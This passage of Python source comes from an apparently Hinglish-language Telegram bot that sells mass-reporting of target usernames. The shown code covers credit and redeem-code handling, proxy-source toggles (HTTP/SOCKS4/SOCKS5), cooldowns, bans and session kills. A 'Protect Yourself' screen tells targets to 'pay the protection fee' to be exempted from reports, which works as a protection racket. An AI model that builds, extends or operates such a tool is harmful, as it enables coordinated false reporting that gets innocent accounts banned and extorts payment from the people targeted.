@dp.message(AdminState.add_protected)
async def adm_add_prot(msg: Message, state: FSMContext):
    if not is_admin(msg.from_user.id): return
    await state.clear()
    entry = msg.text.strip()
    if not entry:
        await msg.answer(f"❌ {sc('Kuch bhejo toh.')}")
        return
    db = get_db()
    protected = db["settings"].setdefault("protected_targets", [])
    # normalize for storage
    entry_norm = entry.lstrip("@").strip()
    if entry_norm in [e.lstrip("@").strip() for e in protected]:
        await msg.answer(
            f"ℹ️ <code>{entry}</code> {sc('already in protected list.')}",
            parse_mode="HTML",
        )
        return
    protected.append(entry_norm)
    save_db(db)
    await msg.answer(
        f"✅ <b>{sc('Protected target added!')}</b>\n\n"
        f"🛡 <code>{entry_norm}</code> {sc('is now saved.')}\n"
        f"{sc('No one can report this target anymore.')}",
        parse_mode="HTML",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [Btn(text=f"🛡 {sc('Add Another')}", callback_data="adm_add_prot", style="success")],
            [Btn(text=f"🏠 {sc('Admin Panel')}",    callback_data="adm_stats", style="primary")],
        ]),
    )


@dp.callback_query(F.data == "adm_rem_prot")
async def adm_rem_prot_start(cb: CallbackQuery, state: FSMContext):
    if not is_admin(cb.from_user.id):
        await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    db        = get_db()
    protected = db["settings"].get("protected_targets", [])
    if not protected:
        await safe_edit(cb, f"ℹ️ {sc('Protected list is empty.')}", back_kb())
        return
    rows = [
        [Btn(text=f"🗑 {entry}", callback_data=f"rm_prot_{i}", style="danger")]
        for i, entry in enumerate(protected)
    ]
    rows.append([Btn(text=f"🏠 {sc('Admin Panel')}", callback_data="adm_stats", style="primary")])
    await safe_edit(
        cb,
        f"🛡 <b>{sc('REMOVE PROTECTED TARGET')}</b>\n"
        f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
        f"{sc('Kaun sa target remove karna hai?')}",
        InlineKeyboardMarkup(inline_keyboard=rows),
    )


@dp.callback_query(F.data.startswith("rm_prot_"))
async def adm_do_rem_prot(cb: CallbackQuery):
    if not is_admin(cb.from_user.id):
        await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    idx = int(cb.data[len("rm_prot_"):])
    db  = get_db()
    protected = db["settings"].get("protected_targets", [])
    if idx < len(protected):
        removed = protected.pop(idx)
        save_db(db)
        await safe_edit(
            cb,
            f"✅ <b>{sc('Removed from protected list:')}</b>\n<code>{removed}</code>",
            InlineKeyboardMarkup(inline_keyboard=[
                [Btn(text=f"🏠 {sc('Admin Panel')}", callback_data="adm_stats", style="primary")],
            ]),
        )
    else:
        await safe_edit(cb, f"❌ {sc('Index not found.')}", back_kb())


# ══════════════════════════════════════════════════════════════
#  REDEEM CODE MANAGEMENT — ADMIN
# ══════════════════════════════════════════════════════════════

@dp.callback_query(F.data == "adm_create_redeem")
async def adm_create_redeem_start(cb: CallbackQuery, state: FSMContext):
    if not is_admin(cb.from_user.id):
        await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    await safe_edit(
        cb,
        f"🎟 <b>{sc('CREATE REDEEM CODE')}</b>\n"
        f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
        f"{sc('Step 1/3 — Code ka naam bhejo')}\n"
        f"<i>{sc('Example:')} <code>SOONBAN50</code></i>",
        back_kb(),
    )
    await state.set_state(AdminState.create_redeem)


@dp.message(AdminState.create_redeem)
async def adm_create_redeem_name(msg: Message, state: FSMContext):
    if not is_admin(msg.from_user.id): return
    code = msg.text.strip().upper()
    db   = get_db()
    if code in db.get("redeem_codes", {}):
        await msg.answer(f"⚠️ <code>{code}</code> {sc('already exists. Dusra naam bhejo.')}", parse_mode="HTML")
        return
    await state.update_data(code=code)
    await msg.answer(
        f"✅ Code: <code>{code}</code>\n\n"
        f"💳 <b>{sc('Step 2/3 — Kitne credits dene hain?')}</b>",
        parse_mode="HTML",
    )
    await state.set_state(AdminState.create_redeem_cr)


@dp.message(AdminState.create_redeem_cr)
async def adm_create_redeem_credits(msg: Message, state: FSMContext):
    if not is_admin(msg.from_user.id): return
    if not msg.text.strip().isdigit():
        await msg.answer(f"❌ {sc('Valid number bhejo.')}")
        return
    await state.update_data(credits=int(msg.text.strip()))
    await msg.answer(
        f"👥 <b>{sc('Step 3/3 — Max uses? (kitne log use kar sakenge)')}</b>\n"
        f"<i>{sc('Example: 50 (0 = unlimited)')}</i>",
        parse_mode="HTML",
    )
    await state.set_state(AdminState.create_redeem_mx)


@dp.message(AdminState.create_redeem_mx)
async def adm_create_redeem_max(msg: Message, state: FSMContext):
    if not is_admin(msg.from_user.id): return
    if not msg.text.strip().isdigit():
        await msg.answer(f"❌ {sc('Valid number bhejo.')}")
        return
    data     = await state.get_data()
    await state.clear()
    max_uses = int(msg.text.strip())
    if max_uses == 0:
        max_uses = 999999
    code    = data["code"]
    credits = data["credits"]
    db      = get_db()
    db.setdefault("redeem_codes", {})[code] = {
        "credits":  credits,
        "max_uses": max_uses,
        "used_by":  [],
    }
    save_db(db)
    await msg.answer(
        f"✅ <b>{sc('REDEEM CODE CREATED!')}</b>\n"
        f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
        f"🔑  <b>{sc('Code')}</b>      »  <code>{code}</code>\n"
        f"💳  <b>{sc('Credits')}</b>   »  <b>{credits}</b>\n"
        f"👥  <b>{sc('Max Uses')}</b>  »  <b>{'∞' if max_uses == 999999 else max_uses}</b>",
        parse_mode="HTML",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [Btn(text=f"🎟 {sc('Create Another')}", callback_data="adm_create_redeem", style="success")],
            [Btn(text=f"📋 {sc('List Codes')}",     callback_data="adm_list_redeem", style="primary")],
            [Btn(text=f"🏠 {sc('Admin Panel')}",        callback_data="adm_stats", style="primary")],
        ]),
    )
    await send_log(
        f"🎟 <b>{sc('NEW REDEEM CODE')}</b>\n"
        f"🔑 <code>{code}</code>\n"
        f"💳 Credits: <b>{credits}</b>\n"
        f"👥 Max: <b>{'∞' if max_uses == 999999 else max_uses}</b>"
    )


@dp.callback_query(F.data == "adm_list_redeem")
async def adm_list_redeem(cb: CallbackQuery):
    if not is_admin(cb.from_user.id):
        await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    db    = get_db()
    codes = db.get("redeem_codes", {})
    if not codes:
        await safe_edit(cb, f"ℹ️ {sc('Koi redeem code nahi hai.')}", back_kb())
        return
    lines = []
    for code, entry in codes.items():
        used = len(entry.get("used_by", []))
        mx   = entry.get("max_uses", 1)
        cr   = entry.get("credits", 0)
        lines.append(
            f"🔑 <code>{code}</code>\n"
            f"   💳 <b>{cr}</b> cr  |  👥 <b>{used}/{('∞' if mx == 999999 else mx)}</b>"
        )
    text = (
        f"📋 <b>{sc('REDEEM CODES')}</b>\n"
        f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
        + "\n\n".join(lines)
    )
    await safe_edit(
        cb, text,
        InlineKeyboardMarkup(inline_keyboard=[
            [Btn(text=f"🎟 {sc('Create Code')}", callback_data="adm_create_redeem", style="success")],
            [Btn(text=f"🗑 {sc('Delete Code')}",  callback_data="adm_del_redeem", style="danger")],
            [Btn(text=f"🏠 {sc('Admin Panel')}",     callback_data="adm_stats", style="primary")],
        ]),
    )


@dp.callback_query(F.data == "adm_del_redeem")
async def adm_del_redeem_start(cb: CallbackQuery):
    if not is_admin(cb.from_user.id):
        await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    db    = get_db()
    codes = db.get("redeem_codes", {})
    if not codes:
        await safe_edit(cb, f"ℹ️ {sc('Koi code nahi hai.')}", back_kb())
        return
    rows = [
        [Btn(text=f"🗑 {code}  ({entry['credits']} cr)", callback_data=f"del_rc_{code}", style="danger")]
        for code, entry in codes.items()
    ]
    rows.append([Btn(text=f"🏠 {sc('Admin Panel')}", callback_data="adm_stats", style="primary")])
    await safe_edit(
        cb,
        f"🗑 <b>{sc('DELETE REDEEM CODE')}</b>\n"
        f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
        f"{sc('Kaun sa delete karna hai?')}",
        InlineKeyboardMarkup(inline_keyboard=rows),
    )


@dp.callback_query(F.data.startswith("del_rc_"))
async def adm_do_del_redeem(cb: CallbackQuery):
    if not is_admin(cb.from_user.id):
        await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    code = cb.data[len("del_rc_"):]
    db   = get_db()
    if code in db.get("redeem_codes", {}):
        del db["redeem_codes"][code]
        save_db(db)
        await safe_edit(
            cb,
            f"✅ <b>{sc('Code deleted:')}</b> <code>{code}</code>",
            InlineKeyboardMarkup(inline_keyboard=[
                [Btn(text=f"🏠 {sc('Admin Panel')}", callback_data="adm_stats", style="primary")],
            ]),
        )
    else:
        await safe_edit(cb, f"❌ {sc('Code nahi mila.')}", back_kb())


# ─── set start video ─────────────────────────────────────────

@dp.callback_query(F.data == "adm_set_video")
async def adm_set_video_start(cb: CallbackQuery, state: FSMContext):
    if not is_admin(cb.from_user.id):
        await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    db = get_db()
    sm      = db["settings"].get("start_media", {"type": "", "file_id": ""})
    current = f"{sm.get('type','none')} — <code>{sm.get('file_id','') or sc('None')}</code>"
    await safe_edit(
        cb,
        f"🎬 <b>{sc('SET START MEDIA')}</b>\n"
        f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
        f"📎 <b>{sc('Current:')}</b> {current}\n\n"
        f"─────────────────────────\n"
        f"🎥 {sc('Video, Photo, Sticker, ya Animation forward karo.')}\n"
        f"0 {sc('bhejo to media remove ho jaayega.')}\n\n"
        f"<i>{sc('Jo bhi bhejoge, start message ke saath dikhega.')}</i>",
        back_kb(),
    )
    await state.set_state(AdminState.set_video_id)


@dp.message(AdminState.set_video_id)
async def adm_set_video_id(msg: Message, state: FSMContext):
    if not is_admin(msg.from_user.id): return
    await state.clear()
    db = get_db()

    # detect media type
    media_type = None
    file_id    = None
    if msg.video:
        media_type, file_id = "video",     msg.video.file_id
    elif msg.photo:
        media_type, file_id = "photo",     msg.photo[-1].file_id
    elif msg.sticker:
        media_type, file_id = "sticker",   msg.sticker.file_id
    elif msg.animation:
        media_type, file_id = "animation", msg.animation.file_id
    elif msg.document:
        media_type, file_id = "document",  msg.document.file_id

    if media_type and file_id:
        db["settings"]["start_media"]   = {"type": media_type, "file_id": file_id}
        db["settings"]["start_video_id"] = file_id if media_type == "video" else db["settings"].get("start_video_id", "")
        save_db(db)
        await msg.answer(
            f"✅ <b>{sc('START MEDIA SET!')}</b>\n\n"
            f"📎 <b>{sc('Type:')}</b> <code>{media_type}</code>\n"
            f"🔑 <b>{sc('File ID:')}</b>\n<code>{file_id}</code>",
            parse_mode="HTML", reply_markup=back_kb(),
        )
        return

    text = msg.text.strip() if msg.text else ""
    if text == "0":
        db["settings"]["start_media"]    = {"type": "", "file_id": ""}
        db["settings"]["start_video_id"] = ""
        save_db(db)
        await msg.answer(f"✅ {sc('Start media removed.')}", parse_mode="HTML", reply_markup=back_kb())
        return

    await msg.answer(
        f"❌ {sc('Koi media nahi mila.')}\n\n"
        f"<i>{sc('Video, Photo, Sticker, ya Animation bhejo, ya 0 bhejo remove karne ke liye.')}</i>",
        parse_mode="HTML", reply_markup=back_kb(),
    )


# ══════════════════════════════════════════════════════════════
#  TEXT COMMAND FALLBACKS
# ══════════════════════════════════════════════════════════════

@dp.message(Command("report"))
async def cmd_report(msg: Message, state: FSMContext):
    uid = msg.from_user.id
    if sessions.get(uid, {}).get("running"):
        await msg.answer(f"⚠️ {sc('Session chal raha hai. /stop karo pehle.')}")
        return
    db   = get_db()
    user = get_user(db, uid)
    cpr  = db["settings"]["credits_per_report"]
    if user["credits"] < cpr and uid not in ADMIN_IDS:
        await msg.answer(f"❌ {sc('Credits khatam!')} {user['credits']}/{cpr} chahiye.", parse_mode="HTML")
        return
    await msg.answer(f"🎯 <b>{sc('Username bhejo')}</b>", parse_mode="HTML")
    await state.set_state(ReportState.waiting_username)


@dp.message(Command("stop"))
async def cmd_stop(msg: Message):
    uid = msg.from_user.id
    s   = sessions.get(uid)
    if not s or not s.get("running"):
        await msg.answer(f"ℹ️ {sc('Koi session nahi.')}")
        return
    s["running"] = False
    db   = get_db()
    user = get_user(db, uid)
    await msg.answer(LIVE_TEXT(s, user["credits"], db["settings"]["credits_per_report"]), parse_mode="HTML")


@dp.message(Command("status"))
async def cmd_status(msg: Message):
    uid = msg.from_user.id
    s   = sessions.get(uid)
    db  = get_db()
    user = get_user(db, uid)
    if not s:
        await msg.answer(
            f"ℹ️ {sc('Koi session nahi.')}\n\n💳 {sc('Credits:')} <b>{user['credits']}</b>",
            parse_mode="HTML", reply_markup=back_kb(),
        )
        return
    await msg.answer(LIVE_TEXT(s, user["credits"], db["settings"]["credits_per_report"]), parse_mode="HTML", reply_markup=live_kb(uid))


# ══════════════════════════════════════════════════════════════
#  LEADERBOARD
# ══════════════════════════════════════════════════════════════

@dp.callback_query(F.data == "nav_leaderboard")
async def nav_leaderboard(cb: CallbackQuery):
    await safe_answer(cb)
    db    = get_db()
    users = db.get("users", {})
    top   = sorted(users.values(), key=lambda u: u.get("referrals", 0), reverse=True)[:10]
    entries = []
    for u in top:
        try:
            chat = await bot.get_chat(u["id"])
            name = chat.first_name or chat.username or str(u["id"])
        except Exception:
            name = str(u["id"])
        entries.append((name, u.get("referrals", 0), u.get("total_reports", 0)))
    await safe_edit(cb, LEADERBOARD_TEXT(entries), back_kb())


# ══════════════════════════════════════════════════════════════
#  DAILY BONUS
# ══════════════════════════════════════════════════════════════

@dp.callback_query(F.data == "nav_daily")
async def nav_daily(cb: CallbackQuery):
    await safe_answer(cb)
    uid  = cb.from_user.id
    db   = get_db()
    user = get_user(db, uid)
    if not db["settings"].get("daily_claim_enabled", True):
        await safe_edit(
            cb,
            f"❌ <b>{sc('DAILY CLAIM DISABLED')}</b>\n\n"
            f"<i>{sc('Admin ne daily claim off kar diya hai.')}</i>",
            back_kb(),
        )
        return
    if not can_claim_daily(user, db):
        last   = user.get("last_daily_claim", 0)
        wait   = 86400 - (int(time.time()) - last)
        hrs    = wait // 3600
        mins   = (wait % 3600) // 60
        is_prem = is_premium(uid, db)
        await safe_edit(
            cb,
            f"⏳ <b>{sc('ALREADY CLAIMED')}</b>\n"
            f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
            f"🔥 {sc('Streak:')} <b>{user.get('streak', 0)}</b> days\n"
            f"💎 {sc('Premium:')} <b>{'✅' if is_prem else '❌'}</b>\n\n"
            f"⌛ {sc('Next claim in')} <b>{hrs}h {mins}m</b>",
            back_kb(),
        )
        return
    added, streak = claim_daily(user, db)
    save_user(db, uid, user)
    is_prem = is_premium(uid, db)
    base_cr = db["settings"].get("daily_claim_credits", 3) if is_prem else 1
    streak_msg = ""
    if added > base_cr:
        streak_msg = f"\n🎊 <b>{sc('7-DAY STREAK BONUS!')} +{added - base_cr} {sc('extra credits!')}</b>"
    prem_msg = f"\n💎 <b>{sc('Premium bonus: +')}{base_cr - 1} {sc('extra!')}</b>" if is_prem and base_cr > 1 else ""
    await safe_edit(
        cb,
        f"🎁 <b>{sc('DAILY BONUS CLAIMED!')}</b>\n"
        f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
        f"💳 <b>+{added} credit{'s' if added > 1 else ''}</b> {sc('added!')}{prem_msg}{streak_msg}\n\n"
        f"🔥 {sc('Streak:')} <b>{streak}</b> days\n"
        f"💰 {sc('Balance:')} <b>{user['credits']}</b>\n\n"
        f"─────────────────────────\n"
        f"<i>{sc('Come back in 24 hours for your next bonus!')}</i>",
        back_kb(),
    )


# ══════════════════════════════════════════════════════════════
#  AUTO DAILY BONUS NOTIFIER (background task)
# ══════════════════════════════════════════════════════════════

async def daily_bonus_notifier():
    """Runs every 30 min, pings users whose 24h is up."""
    await asyncio.sleep(60)   # warm-up delay
    while True:
        try:
            db    = get_db()
            me    = await bot.get_me()
            now   = int(time.time())
            for uid_str, user in db["users"].items():
                uid = int(uid_str)
                if is_banned(uid, db):
                    continue
                last = user.get("last_daily_claim", 0)
                if last == 0:
                    continue   # never claimed yet, start message handles intro
                if (now - last) >= 86400:
                    # only notify if not already notified since claim
                    notify_ts = user.get("daily_notify_ts", 0)
                    if notify_ts <= last:
                        try:
                            await bot.send_message(
                                uid,
                                f"🎁 <b>{sc('DAILY BONUS READY!')}</b>\n\n"
                                f"🔥 {sc('Your 24h is up! Claim your free credit.')}\n"
                                f"<i>{sc('Streak:')}</i> <b>{user.get('streak', 0)}</b> days",
                                parse_mode="HTML",
                                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                                    [Btn(text="🎁 ᴄʟᴀɪᴍ ᴅᴀɪʟʏ ʙᴏɴᴜꜱ", callback_data="nav_daily", style="success")],
                                    [Btn(text="🏠 ᴍᴇɴᴜ", callback_data="nav_menu", style="primary")],
                                ]),
                            )
                            # mark notified
                            user["daily_notify_ts"] = now
                            db["users"][uid_str] = user
                            save_db(db)
                        except Exception:
                            pass
                        await asyncio.sleep(0.05)
        except Exception:
            pass
        await asyncio.sleep(1800)   # check every 30 min


# ══════════════════════════════════════════════════════════════
#  ADMIN — BAN / UNBAN
# ══════════════════════════════════════════════════════════════

@dp.callback_query(F.data == "adm_ban_user")
async def adm_ban_start(cb: CallbackQuery, state: FSMContext):
    if not is_admin(cb.from_user.id): await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    await safe_edit(cb, f"🚫 <b>{sc('BAN USER')}</b>\n\n{sc('User ID bhejo jise ban karna hai:')}", back_kb())
    await state.set_state(AdminState.ban_user)

@dp.message(AdminState.ban_user)
async def adm_do_ban(msg: Message, state: FSMContext):
    if not is_admin(msg.from_user.id): return
    await state.clear()
    if not msg.text.strip().isdigit():
        await msg.answer(f"❌ {sc('Valid user ID bhejo.')}"); return
    uid = int(msg.text.strip())
    db  = get_db()
    banned = db["settings"].setdefault("banned_users", [])
    if uid in banned:
        await msg.answer(f"ℹ️ User <code>{uid}</code> already banned.", parse_mode="HTML"); return
    banned.append(uid)
    # kill active session if any
    s = sessions.get(uid)
    if s: s["running"] = False
    save_db(db)
    await msg.answer(f"✅ <b>User <code>{uid}</code> banned.</b>", parse_mode="HTML")
    try:
        await bot.send_message(uid, f"🚫 <b>{sc('You have been banned from this bot.')}</b>\n{sc('Contact:')} {ADMIN_USERNAME}", parse_mode="HTML")
    except Exception: pass
    await send_log(f"🚫 <b>BANNED</b>: <code>{uid}</code> by admin")

@dp.callback_query(F.data == "adm_unban_user")
async def adm_unban_start(cb: CallbackQuery, state: FSMContext):
    if not is_admin(cb.from_user.id): await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    db      = get_db()
    banned  = db["settings"].get("banned_users", [])
    if not banned:
        await safe_edit(cb, f"ℹ️ {sc('No banned users.')}", back_kb()); return
    rows = [[Btn(text=f"✅ Unban {uid}", callback_data=f"do_unban_{uid}", style="success")] for uid in banned]
    rows.append([Btn(text="🏠 Back", callback_data="nav_menu", style="primary")])
    await safe_edit(cb, f"✅ <b>{sc('Select user to unban:')}</b>", InlineKeyboardMarkup(inline_keyboard=rows))

@dp.callback_query(F.data.startswith("do_unban_"))
async def adm_do_unban(cb: CallbackQuery):
    if not is_admin(cb.from_user.id): await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    uid = int(cb.data[len("do_unban_"):])
    db  = get_db()
    banned = db["settings"].get("banned_users", [])
    if uid in banned:
        banned.remove(uid)
        save_db(db)
    await safe_edit(cb, f"✅ User <code>{uid}</code> unbanned.", back_kb())
    try:
        await bot.send_message(uid, f"✅ <b>{sc('You have been unbanned!')}</b>", parse_mode="HTML")
    except Exception: pass
    await send_log(f"✅ <b>UNBANNED</b>: <code>{uid}</code>")


# ══════════════════════════════════════════════════════════════
#  ADMIN — COOLDOWN TOGGLE & SET
# ══════════════════════════════════════════════════════════════

@dp.callback_query(F.data == "adm_toggle_cd")
async def adm_toggle_cd(cb: CallbackQuery):
    if not is_admin(cb.from_user.id): await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    db  = get_db()
    cur = db["settings"].get("cooldown_enabled", False)
    db["settings"]["cooldown_enabled"] = not cur
    save_db(db)
    state_str = sc("ON ✅") if not cur else sc("OFF ❌")
    await safe_edit(cb, f"⏱ <b>{sc('Cooldown')} {state_str}</b>\n\n{sc('Current:')} <b>{db['settings']['cooldown_seconds']}s</b>", admin_kb())

@dp.callback_query(F.data == "adm_set_cd")
async def adm_set_cd_start(cb: CallbackQuery, state: FSMContext):
    if not is_admin(cb.from_user.id): await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    db = get_db()
    await safe_edit(cb, f"⏱ <b>{sc('Cooldown seconds set karo')}</b>\n\n{sc('Current:')} <b>{db['settings']['cooldown_seconds']}s</b>\n{sc('Naya value bhejo (seconds):')}", back_kb())
    await state.set_state(AdminState.set_cd)

@dp.message(AdminState.set_cd)
async def adm_set_cd(msg: Message, state: FSMContext):
    if not is_admin(msg.from_user.id): return
    await state.clear()
    if not msg.text.strip().isdigit(): await msg.answer(f"❌ {sc('Valid number bhejo.')}"); return
    val = int(msg.text.strip())
    db  = get_db()
    db["settings"]["cooldown_seconds"] = val
    save_db(db)
    await msg.answer(f"✅ {sc('Cooldown set to')} <b>{val}s</b> ({val//60}m)", parse_mode="HTML")


# ══════════════════════════════════════════════════════════════
#  ADMIN — DAILY LIMIT TOGGLE & SET
# ══════════════════════════════════════════════════════════════

@dp.callback_query(F.data == "adm_toggle_dl")
async def adm_toggle_dl(cb: CallbackQuery):
    if not is_admin(cb.from_user.id): await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    db  = get_db()
    cur = db["settings"].get("daily_limit_enabled", False)
    db["settings"]["daily_limit_enabled"] = not cur
    save_db(db)
    state_str = sc("ON ✅") if not cur else sc("OFF ❌")
    await safe_edit(cb, f"📅 <b>{sc('Daily Limit')} {state_str}</b>\n\n{sc('Limit:')} <b>{db['settings']['daily_limit_count']}</b> reports/day", admin_kb())

@dp.callback_query(F.data == "adm_set_dl")
async def adm_set_dl_start(cb: CallbackQuery, state: FSMContext):
    if not is_admin(cb.from_user.id): await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    db = get_db()
    await safe_edit(cb, f"🔢 <b>{sc('Daily limit count set karo')}</b>\n\n{sc('Current:')} <b>{db['settings']['daily_limit_count']}</b>\n{sc('Naya value bhejo:')}", back_kb())
    await state.set_state(AdminState.set_dl)

@dp.message(AdminState.set_dl)
async def adm_set_dl(msg: Message, state: FSMContext):
    if not is_admin(msg.from_user.id): return
    await state.clear()
    if not msg.text.strip().isdigit(): await msg.answer(f"❌ {sc('Valid number bhejo.')}"); return
    val = int(msg.text.strip())
    db  = get_db()
    db["settings"]["daily_limit_count"] = val
    save_db(db)
    await msg.answer(f"✅ {sc('Daily limit set to')} <b>{val}</b> reports/day", parse_mode="HTML")


# ══════════════════════════════════════════════════════════════
#  ADMIN — PROXY SOURCE TOGGLE
# ══════════════════════════════════════════════════════════════

@dp.callback_query(F.data == "adm_proxy_toggle")
async def adm_proxy_toggle(cb: CallbackQuery):
    if not is_admin(cb.from_user.id): await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    db      = get_db()
    enabled = db["settings"].get("proxy_sources_enabled", {"http": True, "socks4": True, "socks5": True})
    def icon(k): return "✅" if enabled.get(k, True) else "❌"
    await safe_edit(
        cb,
        f"🌐 <b>{sc('PROXY SOURCES TOGGLE')}</b>\n\n"
        f"HTTP   {icon('http')}\n"
        f"SOCKS4 {icon('socks4')}\n"
        f"SOCKS5 {icon('socks5')}\n\n"
        f"<i>{sc('Toggle karo:')}</i>",
        InlineKeyboardMarkup(inline_keyboard=[
            [Btn(text=f"🌐 HTTP {icon('http')}",   callback_data="proxy_tog_http",   style="primary")],
            [Btn(text=f"🔌 SOCKS4 {icon('socks4')}", callback_data="proxy_tog_socks4", style="primary")],
            [Btn(text=f"🔒 SOCKS5 {icon('socks5')}", callback_data="proxy_tog_socks5", style="primary")],
            [Btn(text="🏠 Back", callback_data="adm_stats", style="primary")],
        ]),
    )

@dp.callback_query(F.data.startswith("proxy_tog_"))
async def adm_do_proxy_toggle(cb: CallbackQuery):
    if not is_admin(cb.from_user.id): await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    ptype   = cb.data[len("proxy_tog_"):]
    db      = get_db()
    enabled = db["settings"].setdefault("proxy_sources_enabled", {"http": True, "socks4": True, "socks5": True})
    enabled[ptype] = not enabled.get(ptype, True)
    save_db(db)
    # refresh same menu
    def icon(k): return "✅" if enabled.get(k, True) else "❌"
    await safe_edit(
        cb,
        f"🌐 <b>{sc('PROXY SOURCES TOGGLE')}</b>\n\n"
        f"HTTP   {icon('http')}\n"
        f"SOCKS4 {icon('socks4')}\n"
        f"SOCKS5 {icon('socks5')}",
        InlineKeyboardMarkup(inline_keyboard=[
            [Btn(text=f"🌐 HTTP {icon('http')}",     callback_data="proxy_tog_http",   style="primary")],
            [Btn(text=f"🔌 SOCKS4 {icon('socks4')}", callback_data="proxy_tog_socks4", style="primary")],
            [Btn(text=f"🔒 SOCKS5 {icon('socks5')}", callback_data="proxy_tog_socks5", style="primary")],
            [Btn(text="🏠 Back", callback_data="adm_stats", style="primary")],
        ]),
    )


# ══════════════════════════════════════════════════════════════
#  ADMIN — GLOBAL SESSION KILL
# ══════════════════════════════════════════════════════════════

@dp.callback_query(F.data == "adm_kill_all")
async def adm_kill_all(cb: CallbackQuery):
    if not is_admin(cb.from_user.id): await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    killed = 0
    for uid, s in sessions.items():
        if s.get("running"):
            s["running"] = False
            killed += 1
            try:
                await bot.send_message(
                    uid,
                    f"⛔ <b>{sc('Session killed by admin.')}</b>",
                    parse_mode="HTML", reply_markup=back_kb(),
                )
            except Exception: pass
    await safe_edit(cb, f"💀 <b>{sc('ALL SESSIONS KILLED')}</b>\n\n{sc('Killed:')} <b>{killed}</b> sessions", admin_kb())
    await send_log(f"💀 <b>GLOBAL KILL</b> by admin — {killed} sessions stopped")


# ══════════════════════════════════════════════════════════════
#  ADMIN — EXPORT USERS CSV
# ══════════════════════════════════════════════════════════════

@dp.callback_query(F.data == "adm_export_csv")
async def adm_export_csv(cb: CallbackQuery):
    if not is_admin(cb.from_user.id): await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    import csv, io
    db    = get_db()
    users = db.get("users", {})
    output = io.StringIO()
    writer = csv.writer(output)
    writer.writerow(["id", "credits", "referrals", "total_reports", "unlocked", "streak", "joined"])
    for u in users.values():
        writer.writerow([
            u.get("id"), u.get("credits"), u.get("referrals"),
            u.get("total_reports"), u.get("unlocked"),
            u.get("streak", 0),
            datetime.fromtimestamp(u.get("joined", 0)).strftime("%Y-%m-%d %H:%M"),
        ])
    csv_bytes = output.getvalue().encode("utf-8")
    from aiogram.types import BufferedInputFile
    await bot.send_document(
        cb.from_user.id,
        document=BufferedInputFile(csv_bytes, filename=f"users_{datetime.now().strftime('%Y%m%d_%H%M')}.csv"),
        caption=f"📤 <b>{sc('Users export')}</b> — {len(users)} users",
        parse_mode="HTML",
    )

# ══════════════════════════════════════════════════════════════
#  HOSTING-STABLE POLLING
# ══════════════════════════════════════════════════════════════

# ══════════════════════════════════════════════════════════════
#  PROTECT YOURSELF (user-facing)
# ══════════════════════════════════════════════════════════════

@dp.callback_query(F.data == "nav_protect")
async def nav_protect(cb: CallbackQuery):
    await safe_answer(cb)
    uid = cb.from_user.id
    db  = get_db()
    protected = db["settings"].get("protected_targets", [])
    prot_count = len(protected)
    is_prot = is_protected(str(uid), protected)

    await safe_edit(
        cb,
        f"🛡 <b>{sc('PROTECT YOURSELF')}</b>\n"
        f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
        f"🔢 <b>{sc('Total protected IDs/Channels:')}</b> <code>{prot_count}</code>\n\n"
        f"─────────────────────────\n"
        f"🛡 {sc('Your status:')} <b>{'✅ Protected' if is_prot else '❌ Not Protected'}</b>\n\n"
        f"─────────────────────────\n"
        f"💬 <b>{sc('How to get protected:')}</b>\n"
        f"<i>{sc('Contact admin, pay the protection fee, and your')}\n"
        f"{sc('ID or channel will be added to the protected list.')}\n"
        f"{sc('No one will be able to report you through this bot.')}</i>\n\n"
        f"📞 <b>{sc('Admin:')}</b> {ADMIN_USERNAME}",
        InlineKeyboardMarkup(inline_keyboard=[
            [Btn(text=f"💬 {sc('Contact Admin to Protect')}", url=f"https://t.me/{ADMIN_USERNAME.lstrip('@')}", style="success")],
            [Btn(text=f"🏠 {sc('Back to Menu')}", callback_data="nav_menu", style="primary")],
        ]),
    )


# ══════════════════════════════════════════════════════════════
#  PREMIUM ADMIN HANDLERS
# ══════════════════════════════════════════════════════════════

@dp.callback_query(F.data == "adm_add_premium")
async def adm_add_premium_start(cb: CallbackQuery, state: FSMContext):
    if not is_admin(cb.from_user.id): await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    db = get_db()
    prem = db["settings"].get("premium_users", [])
    prem_str = ", ".join(str(u) for u in prem) or sc("None")
    await safe_edit(
        cb,
        f"💎 <b>{sc('GIVE PREMIUM')}</b>\n\n"
        f"{sc('Current premium users:')} <code>{prem_str}</code>\n\n"
        f"{sc('User ID bhejo jise premium dena hai:')}",
        back_kb(),
    )
    await state.set_state(AdminState.add_premium_uid)


